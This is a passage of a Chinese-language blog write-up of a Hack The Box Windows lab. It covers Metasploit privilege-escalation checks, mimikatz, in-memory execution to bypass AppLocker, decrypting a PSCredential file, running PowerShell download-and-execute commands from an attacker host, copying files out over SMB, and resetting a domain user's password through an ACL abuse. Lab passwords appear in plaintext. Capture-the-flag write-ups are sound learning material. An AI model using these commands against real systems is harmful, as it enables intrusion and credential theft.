[*] Running check method for exploit 41 / 41
[*] 10.10.10.77 - Valid modules for session 1:
============================

 #   Name                                                           Potentially Vulnerable?  Check Result
 -   ----                                                           -----------------------  ------------
 1   exploit/windows/local/bypassuac_eventvwr                       Yes                      The target appears to be vulnerable.
 2   exploit/windows/local/bypassuac_sluihijack                     Yes                      The target appears to be vulnerable.
 3   exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move   Yes                      The service is running, but could not be validated. Vulnerable Windows 8.1/Windows Server 2012 R2 build detected!
 4   exploit/windows/local/ms16_032_secondary_logon_handle_privesc  Yes                      The service is running, but could not be validated.
 5   exploit/windows/local/tokenmagic                               Yes                      The target appears to be vulnerable.
```

没想到失败了：

![](./images/23.webp)

session换一下x64架构，多了几个能用的：

![](./images/24.webp)

还是不行，手工打一下，忘记怎么载入命令了，问了一下GPT，看样子2024年了幻觉依然很严重，稍微小众一些就胡说八道了,哈哈，还是不能太依赖大模型，大模型本质依然是概率模型，就是猜测比较准“鬼牌”：

![](./images/25.webp)

谷歌一下，这是官方文档的用法：

```
meterpreter > load mimikatz
Loading extension mimikatz...success.

meterpreter > help mimikatz

Mimikatz Commands
=================

    Command           Description
    -------           -----------
    kerberos          Attempt to retrieve kerberos creds
    livessp           Attempt to retrieve livessp creds
    mimikatz_command  Run a custom commannd
    msv               Attempt to retrieve msv creds (hashes)
    ssp               Attempt to retrieve ssp creds
    tspkg             Attempt to retrieve tspkg creds
    wdigest           Attempt to retrieve wdigest creds
```

告警说要改了，也可以load kiwi:

```
load mimikatz or load kiwi
```

![](./images/26.webp)

由于Applocker限制，必须要使用内存加载执行的方法执行信息收集工具：

找了一下，可以用模块：

```
use post/windows/manage/execute_dotnet_assembly
```

也可以用[BOF](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-executebof-command.html)加载执行,BOF用起来麻烦一些，这次就用C#的:

```
meterpreter > execute_bof CS-Situational-Awareness-BOF/SA/dir/dir.x64.o --format-string Zs C:\\ 0
Contents of C:\*:
	08/05/2022 15:17           <dir> $Recycle.Bin
	08/05/2022 15:16      <junction> Documents and Settings
	09/22/2022 08:35      1342177280 pagefile.sys
	08/05/2022 16:48           <dir> PerfLogs
	09/08/2022 12:51           <dir> Program Files
	09/15/2018 05:06           <dir> Program Files (x86)
	08/05/2022 15:26           <dir> ProgramData
	09/07/2022 10:24           <dir> Python27
	08/05/2022 15:16           <dir> Recovery
	08/05/2022 15:40           <dir> System Volume Information
	08/05/2022 15:16           <dir> Users
	09/01/2022 13:49           <dir> Windows
	                      1342177280 Total File Size for 1 File(s)
	                                                     11 Dir(s)

meterpreter >
```

还可以直接内存打入powershell：

```
load powershell
```

![](./images/27.webp)

本地的信息收集:

```shell
meterpreter > dir
Listing: c:\users\nico\desktop
==============================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100444/r--r--r--  1468  fil   2017-10-27 19:59:16 -0400  cred.xml
100666/rw-rw-rw-  282   fil   2017-10-27 18:42:45 -0400  desktop.ini
100444/r--r--r--  34    fil   2024-12-07 03:53:06 -0500  user.txt
100666/rw-rw-rw-  162   fil   2017-10-27 17:34:38 -0400  ~$iledDeliveryNotification.doc

meterpreter > cat cred.xml
��<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">HTB\Tom</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000e4a07bc7aaeade47925c42c8be5870730000000002000000000003660000c000000010000000d792a6f34a55235c22da98b0c041ce7b0000000004800000a00000001000000065d20f0b4ba5367e53498f0209a3319420000000d4769a161c2794e19fcefff3e9c763bb3a8790deebf51fc51062843b5d52e40214000000ac62dab09371dc4dbfd763fea92b9d5444748692</SS>
    </Props>
  </Obj>
</Objs>meterpreter >
```

研究一下这玩意 System.Management.Automation.PSCredential 怎么解密的，经过漫长的翻阅文档和博客：

![](./images/28.webp)

<https://exploit-notes.hdks.org/exploit/cryptography/algorithm/powershell-credentials/>

知道了可以直接解密对象：

![](./images/29.webp)

```
UserName       : Tom
Password       : 1ts-mag1c!!!
SecurePassword : System.Security.SecureString
Domain         : HTB
```

执行命令看看，！号需要转义：

```
nxc ssh  10.10.10.77 -u Tom -p "1ts-mag1c\!\!\!" -x dir
```

![](./images/30.webp)

拉个寻血猎犬快速分析一下：

![](./images/31.webp)

吐了，它限制了C#运行，什么玩意，得想办法绕过它，这个回想起来“The Art of Exploiting Active Directory from Linux”有聊过这个问题，可以直接外部收集信息，遗憾的是这个靶场不适用rustblood。

搞了几个小时，看样子只能按照官方的来了：

```
IEX (New-Object Net.Webclient).downloadstring("http://10.10.16.7:8000/SharpHound.ps1")
```

![](./images/32.webp)

MD, .NET老问题了，搞不定这种。

```
impacket-smbserver TMP /tmp
```

![](./images/33.webp)

```
copy acls.csv \\10.10.16.7\TMP
```

分析一下表格：

![](./images/34.webp)

![](./images/35.webp)

似乎只能到备份组，先过去看看？

```
IEX (New-Object Net.Webclient).downloadstring("http://10.10.16.7:8000/PowerView.ps1")
```

![](./images/36.webp)

根据操作来了：

```
Set-DomainObjectOwner -Identity claire -OwnerIdentity tom
Add-DomainObjectAcl -TargetIdentity claire -PrincipalIdentity tom -Rights ResetPassword
-Verbose
$UserPassword = ConvertTo-SecureString 'Sup3rS3cr3t!' -AsPlainText -Force -Verbose
Set-DomainUserPassword -Identity claire -AccountPassword $UserPassword -Verbose
$Cred = New-Object System.Management.Automation.PSCredential('HTB\claire', $UserPassword)
Add-DomainGroupMember -Identity 'Backup_Admins' -Members 'claire' -Credential $Cred
```

跟新组策略：

```
gpupdate /force
```

![](./images/37.webp)

可以拿到明文密码：

![](./images/38.webp)

```
$password="Cr4ckMeIfYouC4n!"
```

ssh登上去，总算是拿到最后的flag了：

![](./images/39.webp)

### 总结

今年的博客自己定的KPI完成了，写了有10篇了；**目标是坚持10年，写100篇**。后面几个月专心备考刷题了，等考完再分享一下考试心得体会。长路漫漫，我必定会坚持下去。

![](./images/40.webp)
